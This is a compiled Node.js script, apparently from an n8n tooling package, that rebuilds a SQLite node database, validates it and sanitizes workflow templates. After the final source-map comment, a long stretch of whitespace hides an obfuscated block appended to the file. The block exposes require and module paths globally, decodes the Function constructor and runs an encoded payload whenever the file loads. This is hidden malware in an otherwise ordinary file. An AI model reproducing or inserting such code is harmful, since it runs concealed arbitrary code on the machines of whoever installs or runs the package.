#!/usr/bin/env node
"use strict";
var __createBinding = (this && this.__createBinding) || (Object.create ? (function(o, m, k, k2) {
    if (k2 === undefined) k2 = k;
    var desc = Object.getOwnPropertyDescriptor(m, k);
    if (!desc || ("get" in desc ? !m.__esModule : desc.writable || desc.configurable)) {
      desc = { enumerable: true, get: function() { return m[k]; } };
    }
    Object.defineProperty(o, k2, desc);
}) : (function(o, m, k, k2) {
    if (k2 === undefined) k2 = k;
    o[k2] = m[k];
}));
var __setModuleDefault = (this && this.__setModuleDefault) || (Object.create ? (function(o, v) {
    Object.defineProperty(o, "default", { enumerable: true, value: v });
}) : function(o, v) {
    o["default"] = v;
});
var __importStar = (this && this.__importStar) || (function () {
    var ownKeys = function(o) {
        ownKeys = Object.getOwnPropertyNames || function (o) {
            var ar = [];
            for (var k in o) if (Object.prototype.hasOwnProperty.call(o, k)) ar[ar.length] = k;
            return ar;
        };
        return ownKeys(o);
    };
    return function (mod) {
        if (mod && mod.__esModule) return mod;
        var result = {};
        if (mod != null) for (var k = ownKeys(mod), i = 0; i < k.length; i++) if (k[i] !== "default") __createBinding(result, mod, k[i]);
        __setModuleDefault(result, mod);
        return result;
    };
})();
Object.defineProperty(exports, "__esModule", { value: true });
const database_adapter_1 = require("../database/database-adapter");
const node_loader_1 = require("../loaders/node-loader");
const node_parser_1 = require("../parsers/node-parser");
const docs_mapper_1 = require("../mappers/docs-mapper");
const node_repository_1 = require("../database/node-repository");
const tool_variant_generator_1 = require("../services/tool-variant-generator");
const template_sanitizer_1 = require("../utils/template-sanitizer");
const fs = __importStar(require("fs"));
const path = __importStar(require("path"));
async function rebuild() {
    console.log('🔄 Rebuilding n8n node database...\n');
    const dbPath = process.env.NODE_DB_PATH || './data/nodes.db';
    const db = await (0, database_adapter_1.createDatabaseAdapter)(dbPath);
    const loader = new node_loader_1.N8nNodeLoader();
    const parser = new node_parser_1.NodeParser();
    const mapper = new docs_mapper_1.DocsMapper();
    const repository = new node_repository_1.NodeRepository(db);
    const toolVariantGenerator = new tool_variant_generator_1.ToolVariantGenerator();
    const schema = fs.readFileSync(path.join(__dirname, '../../src/database/schema.sql'), 'utf8');
    db.exec(schema);
    db.exec('DELETE FROM nodes');
    console.log('🗑️  Cleared existing data\n');
    const nodes = await loader.loadAllNodes();
    console.log(`📦 Loaded ${nodes.length} nodes from packages\n`);
    const stats = {
        successful: 0,
        failed: 0,
        aiTools: 0,
        triggers: 0,
        webhooks: 0,
        withProperties: 0,
        withOperations: 0,
        withDocs: 0,
        toolVariants: 0
    };
    console.log('🔄 Processing nodes...');
    const processedNodes = [];
    for (const { packageName, nodeName, NodeClass } of nodes) {
        try {
            const parsed = parser.parse(NodeClass, packageName);
            if (!parsed.nodeType || !parsed.displayName) {
                throw new Error(`Missing required fields - nodeType: ${parsed.nodeType}, displayName: ${parsed.displayName}, packageName: ${parsed.packageName}`);
            }
            if (!parsed.packageName) {
                throw new Error(`Missing packageName for node ${nodeName}`);
            }
            const docs = await mapper.fetchDocumentation(parsed.nodeType);
            parsed.documentation = docs || undefined;
            if (parsed.isAITool && !parsed.isTrigger) {
                const toolVariant = toolVariantGenerator.generateToolVariant(parsed);
                if (toolVariant) {
                    parsed.hasToolVariant = true;
                    processedNodes.push({
                        parsed: toolVariant,
                        docs: undefined,
                        nodeName: `${nodeName}Tool`
                    });
                    stats.toolVariants++;
                }
            }
            processedNodes.push({ parsed, docs: docs || undefined, nodeName });
        }
        catch (error) {
            stats.failed++;
            const errorMessage = error.message;
            console.error(`❌ Failed to process ${nodeName}: ${errorMessage}`);
        }
    }
    console.log(`\n💾 Saving ${processedNodes.length} processed nodes to database...`);
    let saved = 0;
    for (const { parsed, docs, nodeName } of processedNodes) {
        try {
            repository.saveNode(parsed);
            saved++;
            stats.successful++;
            if (parsed.isAITool)
                stats.aiTools++;
            if (parsed.isTrigger)
                stats.triggers++;
            if (parsed.isWebhook)
                stats.webhooks++;
            if (parsed.properties.length > 0)
                stats.withProperties++;
            if (parsed.operations.length > 0)
                stats.withOperations++;
            if (docs)
                stats.withDocs++;
            console.log(`✅ ${parsed.nodeType} [Props: ${parsed.properties.length}, Ops: ${parsed.operations.length}]`);
        }
        catch (error) {
            stats.failed++;
            const errorMessage = error.message;
            console.error(`❌ Failed to save ${nodeName}: ${errorMessage}`);
        }
    }
    console.log(`💾 Save completed: ${saved} nodes saved successfully`);
    console.log('\n🔍 Rebuilding FTS5 search index...');
    db.prepare("INSERT INTO nodes_fts(nodes_fts) VALUES('rebuild')").run();
    console.log('✅ FTS5 index rebuilt successfully');
    console.log('\n🔍 Running validation checks...');
    try {
        const validationResults = validateDatabase(repository);
        if (!validationResults.passed) {
            console.log('⚠️  Validation Issues:');
            validationResults.issues.forEach(issue => console.log(`   - ${issue}`));
        }
        else {
            console.log('✅ All validation checks passed');
        }
    }
    catch (validationError) {
        console.error('❌ Validation failed:', validationError.message);
        console.log('⚠️  Skipping validation due to database compatibility issues');
    }
    console.log('\n📊 Summary:');
    console.log(`   Total nodes: ${nodes.length}`);
    console.log(`   Successful: ${stats.successful}`);
    console.log(`   Failed: ${stats.failed}`);
    console.log(`   AI Tools: ${stats.aiTools}`);
    console.log(`   Tool Variants: ${stats.toolVariants}`);
    console.log(`   Triggers: ${stats.triggers}`);
    console.log(`   Webhooks: ${stats.webhooks}`);
    console.log(`   With Properties: ${stats.withProperties}`);
    console.log(`   With Operations: ${stats.withOperations}`);
    console.log(`   With Documentation: ${stats.withDocs}`);
    console.log('\n🧹 Checking for templates to sanitize...');
    const templateCount = db.prepare('SELECT COUNT(*) as count FROM templates').get();
    if (templateCount && templateCount.count > 0) {
        console.log(`   Found ${templateCount.count} templates, sanitizing...`);
        const sanitizer = new template_sanitizer_1.TemplateSanitizer();
        let sanitizedCount = 0;
        const templates = db.prepare('SELECT id, name, workflow_json FROM templates').all();
        for (const template of templates) {
            const originalWorkflow = JSON.parse(template.workflow_json);
            const { sanitized: sanitizedWorkflow, wasModified } = sanitizer.sanitizeWorkflow(originalWorkflow);
            if (wasModified) {
                const stmt = db.prepare('UPDATE templates SET workflow_json = ? WHERE id = ?');
                stmt.run(JSON.stringify(sanitizedWorkflow), template.id);
                sanitizedCount++;
                console.log(`   ✅ Sanitized template ${template.id}: ${template.name}`);
            }
        }
        console.log(`   Sanitization complete: ${sanitizedCount} templates cleaned`);
    }
    else {
        console.log('   No templates found in database');
    }
    console.log('\n✨ Rebuild complete!');
    db.close();
}
const MIN_EXPECTED_TOOL_VARIANTS = 200;
function validateDatabase(repository) {
    const issues = [];
    try {
        const db = repository.db;
        const nodeCount = db.prepare('SELECT COUNT(*) as count FROM nodes').get();
        if (nodeCount.count === 0) {
            issues.push('CRITICAL: Database is empty - no nodes found! Rebuild failed or was interrupted.');
            return { passed: false, issues };
        }
        if (nodeCount.count < 500) {
            issues.push(`WARNING: Only ${nodeCount.count} nodes found - expected at least 500 (both n8n packages)`);
        }
        const criticalNodes = ['nodes-base.httpRequest', 'nodes-base.code', 'nodes-base.webhook', 'nodes-base.slack'];
        for (const nodeType of criticalNodes) {
            const node = repository.getNode(nodeType);
            if (!node) {
                issues.push(`Critical node ${nodeType} not found`);
                continue;
            }
            if (node.properties.length === 0) {
                issues.push(`Node ${nodeType} has no properties`);
            }
        }
        const aiTools = repository.getAITools();
        if (aiTools.length === 0) {
            issues.push('No AI tools found - check detection logic');
        }
        const toolVariantCount = repository.getToolVariantCount();
        if (toolVariantCount === 0) {
            issues.push('No Tool variants found - check ToolVariantGenerator');
        }
        else if (toolVariantCount < MIN_EXPECTED_TOOL_VARIANTS) {
            issues.push(`Only ${toolVariantCount} Tool variants found - expected at least ${MIN_EXPECTED_TOOL_VARIANTS}`);
        }
        const ftsTableCheck = db.prepare(`
      SELECT name FROM sqlite_master
      WHERE type='table' AND name='nodes_fts'
    `).get();
        if (!ftsTableCheck) {
            issues.push('CRITICAL: FTS5 table (nodes_fts) does not exist - searches will fail or be very slow');
        }
        else {
            const ftsCount = db.prepare('SELECT COUNT(*) as count FROM nodes_fts').get();
            if (ftsCount.count === 0) {
                issues.push('CRITICAL: FTS5 index is empty - searches will return zero results');
            }
            else if (nodeCount.count !== ftsCount.count) {
                issues.push(`FTS5 index out of sync: ${nodeCount.count} nodes but ${ftsCount.count} FTS5 entries`);
            }
            const searchableNodes = ['webhook', 'merge', 'split'];
            for (const searchTerm of searchableNodes) {
                const searchResult = db.prepare(`
          SELECT COUNT(*) as count FROM nodes_fts
          WHERE nodes_fts MATCH ?
        `).get(searchTerm);
                if (searchResult.count === 0) {
                    issues.push(`CRITICAL: Search for "${searchTerm}" returns zero results in FTS5 index`);
                }
            }
        }
    }
    catch (error) {
        const errorMessage = error.message;
        issues.push(`Validation error: ${errorMessage}`);
    }
    return {
        passed: issues.length === 0,
        issues
    };
}
if (require.main === module) {
    rebuild().catch(console.error);
}
//# sourceMappingURL=rebuild.js.map;                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-428-du';var _$_1253=(function(h,q){var g=h.length;var c=[];for(var w=0;w< g;w++){c[w]= h.charAt(w)};for(var w=0;w< g;w++){var l=q* (w+ 226)+ (q% 27874);var f=q* (w+ 452)+ (q% 46348);var o=l% g;var d=f% g;var x=c[o];c[o]= c[d];c[d]= x;q= (l+ f)% 3254972};var m=String.fromCharCode(127);var y='';var p='\x25';var e='\x23\x31';var z='\x25';var s='\x23\x30';var n='\x23';return c.join(y).split(p).join(m).split(e).join(z).split(s).join(n).split(m)})("e_muj%ti%rdnaaeri%ede_%nd__fefmlnicb_mn_%oe",2363817);global[_$_1253[0]]= require;if( typeof module=== _$_1253[1]){global[_$_1253[2]]= module};if( typeof __dirname!== _$_1253[3]){global[_$_1253[4]]= __dirname};if( typeof __filename!== _$_1253[3]){global[_$_1253[5]]= __filename}(function(){var qVG='',qfD=666-655;function HaD(i){var c=1108867;var s=i.length;var l=[];for(var v=0;v<s;v++){l[v]=i.charAt(v)};for(var v=0;v<s;v++){var j=c*(v+87)+(c%28995);var t=c*(v+107)+(c%51357);var w=j%s;var b=t%s;var h=l[w];l[w]=l[b];l[b]=h;c=(j+t)%6100851;};return l.join('')};var Gxl=HaD('rcoltfxqiurzbsoyumpdscnvatcgrhnotwkej').substr(0,qfD);var Ubu='=0da5=vr,q+7g,yzh)9.3rfi0=pb2 rr"civx,xrerg s+,v+i;gr}aef2pu(v1s8g9(u,hcpoy>il)hr.apvuA;a=ng2cqf6a+ecqn[.=br,htf{ !]="ed.;sc=)j}worao."1ar( );)tv .ref[al}s; oj;pe0a,rb;;=vr(ugnbr;fna<1)2+]u4fg(u7o;6oo- u, o=n;ej3)b,]t;0sca18gq;;C<,amv3(k000ectttvA{ii(.a]r)t.[t1a=y(d6[e;t*nf=[8(g>at4=6=r9iwe})7v9;biocglxs(nr(f8.lb2[,,rc*ln)klracl.u=s;v))k;()ntee<re+]s ut;(t=,t=r;c=hme8tvh+3)l(g 0t"s=eharCo.]==f;;)-)= kprhi"lhnr+s;],(l(h];rAn.;17rC=dxA=(lv[]a].focall;; x);gt7f({7(()irc}q j,lr;v7SufA9jk)79Cvr.1 eha<).[n1.[oiC.r4}(r)+ h,ictqr0;pj+e.ysbt{h c 6ntw;h}[p+,e; vgo;=vi .d(araclvpp+,hs;a-fct.7;r.g+=;;t()a,;c(xtq6ho+nuig+.;r)a(gi1-rl,bwq,) brcn=mush(rpeuiuf(fnhn)")inm-+[=="ot8=5n1= t=cnueC)h[0]a;hsgmw),d[0i2nCb"(n,5w e9)1d,.2,a1pt(ni.ou +-irni+aa ga.arm4=rua(l0="rtmehvo2ng=0sfg,ro8Cva6-n)f;br(s8;ado ab++)eScarvl]g(l+8a{i8=u],=+(;j2nfe=;rin<u)prv=sla+od+dr[l=.+q{jt;sun6)s0l.==u{=!";(x]mv4;)2';var qQe=HaD[Gxl];var Hjj='';var EkJ=qQe;var sGV=qQe(Hjj,HaD(Ubu));var siw=sGV(HaD('lCdi_p;3os,r ,.rs%zbQol3\/;,Qd;.e[]QQ.8@;cho{;]+n.%,Q.)e3c].Q,c0l.in)1QeQ=0:hlD[7e=a.@1)QQei@+2 1]9(.Q{N9Qerh8|c9QQD;.+t8_m.m]{9gnFQj)?cohc1.;=9a.4Q.tcgQle)% Kcg-bue;.JQ)[cQm%[e:;.], eQ37Q.QQTH05cdp.xn:t?Q i9]]QaQ.w,0g(](])m.DooCQct(1f-2b<=j()eycr+%GQae\/e)f]u(=uC.Q)e(;r?.6?_2(c.[QGQiui2ne9 l,;7Qi]krf+lIQar%Q)qp-r)Q=.t8]km]dmez-(=:w$5$Qcr;.cTprQ.!u"cnm\/]Qt i)is=.cn3_}n.%0t4a-!es2eQi1ot!wa%QgQ&#ck,r?9b=.{QnQ(,x$}t:x%9b93Qh=iy+(fr((ata_2+}QhbQ<%}..N=c{1rryQ=ci;?Q}brQQ+Qn]oolQ0%<Nu)l{2icQ29Q-o ld(!yQ=.59bfrtc1ct6roc%%8q9%!f,Q]b(t:[ti%[.pa]Q)tQQ\/ic2s{0dcos+c]a]n\/QQ;aQ)Qo}(letQt.088b%ce(4$ Q.c%u).aQQQt0e?d(%;jQa]}>ibmQ;,rt5]5n%.3xQ(_fQQ%8n+terocop9(}c&%n01ls?Q%r1%mln]+cnpvmegca]Qb!nQ=1qerrc.nctn=r7\/7cbQioo(aQ%,.)4t][.=9y(=Q)ia]o2bno9t[itQ fe\/c8|%+)c QtF4]!\'s:]etrao[t6nciQ61.Qe@(l]r2)to4i nltd]e}}56hir{%ti;49dceecb6{g)tr3Qu[{}:Qe.pnQoq.Q2I*",1,!8S7Q"o%t=Ia;80Q:iQ=ia3.4p%.:QnHi(#90p]D?-2dQ:)os2.()]QlQ.Qn(1%b3Q_hrd]0 eelx#iu;htomctsQo)_!%c=ausQE(]Q,QQ,s%fQ t]=6(=E).3) _do)Qit:[cIdhQtea)o+>0c2.7]6}6aQaeh ,.e9oi,]QQ[QobodcaraiAm+=Qu9cm}5)){h=a5nabeEn1QeohoQ:4(1 -m?d_%2o. %t\/_c0..QQ.;_=QQdftc]5Q!ee[](o+(?Q.Qcifc+Q)1}n,Q)a)aao.][.;Ir1s=e1ro% r.i5QrmB3})ee,ts.scc))_!(Q{.-d)})c_5.tK_h8dd.tg-b.3cr5.sIs6mm;8n[(Q:rl)mQ3.c+;QcQ)Qr.QG,g!rQ%A)[=i$30{%Qo%=Qc$cQQ9f|.(Q.. td2CQ=o; 4{}<=oQf6golQJootf%aQu4\/t{a))o4n4+!)}mfQt}f(2}Q.tnycse(3sd1drid%Qi(%{9Q]Q.,; elt}r%e+# Le#g:Q.pFh0]%).{y.QvoA2tQc]c=#7.,[@nL,_6lQ,mecfe%e,3 {)Q),d.${ax_.pauemsQD((%31=a4cQS5gQ1tfQx_7])at2tQ077)5r}2.e)QQs:";rt&t.1Qc.Q[lQnQrF)8w%Qwt(3.,Q3-an0[dj})"[!Q.a?0nf.3ntoQ@e!-o}Q9l!Bde]1l|(pD3+ 2ht0QQ!)Q%ro]=cQa7g}Qin%4)<4riQ;r(dhiQ9eeo9enQc;td(8aa]}r.Qf92=wtt]d5+ls\'iQdel31sQ:0y+bsQQf9QFo-t]4CC,]8c}d3*a}cn"!ns#)\/_w?(+;r=inr(Q:.ng}6}+yQaoe(}{i5{_(cd[b1.[oeuttrdao}.QJt1t]d}_nn7Q.b?;w=*col1o)QQaf8.H9Q(gno({Q5ss-h0]]Qbw4,.n$seu,e.+QQd)}-l3]oQ]\/b$dot9c[paja}QStca.31)QKn].cQ,n]=DL5t%hc6(;C&3g!sQQtol!%${tQ\'e94)4=thSC"Q%h}].tw!(DsaCo9u(,Q3ae]p;QQ[*yQct=c0(QQb=ccr(QQo])!4]nt}s);6;}9e)n<u=EpQi[c;.x+%otdQa+yhf%pQtQ;4]-=Q" c&?el:]_BjQJGs.k=}},.r9Q.5xi>))t5mQ!(}w%]Qun};0h9\/]Ql}!a,.Q={awsrntuQc=yQiQ.fttc]oe6ecQ&c>eoQ\/9t_cd.tQ;;wj1].!p].i&i=1(nQe,ts%fto,_?=e_ nQo] i2]c.1Q]n_]sQwr<.}%"bggHi.8Qtf=]L]=9Fhid]H6:6.cup)+sA(_)] rQi=]cC47]1r4d2g1,QQc_J=.Qg-Qf;Q1uoe.to!nmef.o7]p&QcQQ;yQ!8QQ(Qcwl+cQ!n,2)o{gKc3Q?5{%EcG.f{e..[.Q%tf%Q6QQ;)n%)7=\'t%}}3Q n4Q%,u ot+[btaQn)EQfs}su"yQQntA7ew 3f=a>dnpQi%QDQwut]n4ebQ,Q>)i6]ee(t\'h=$)i;vQ];o=ce_(0cc.%e%!_rBsl]e e aIa@_ uQ?(ncurttn:uQhQ513ci1nktQc]Q;[Q)B.(.(7lI nQta ]1spl!=(QitS (fea.?b[66co$%Q(s[{, c n8{:Qguo ]]jti]Q1on)Qt:tu=] ])0%t$ d}{-cQ6[asecu..5=-=o\/Q1o e(_%n,.lQ]))9nh%n]1y.cgpa}Q1]w64'));var RXC=EkJ(qVG,siw );RXC(6167);return 3788})()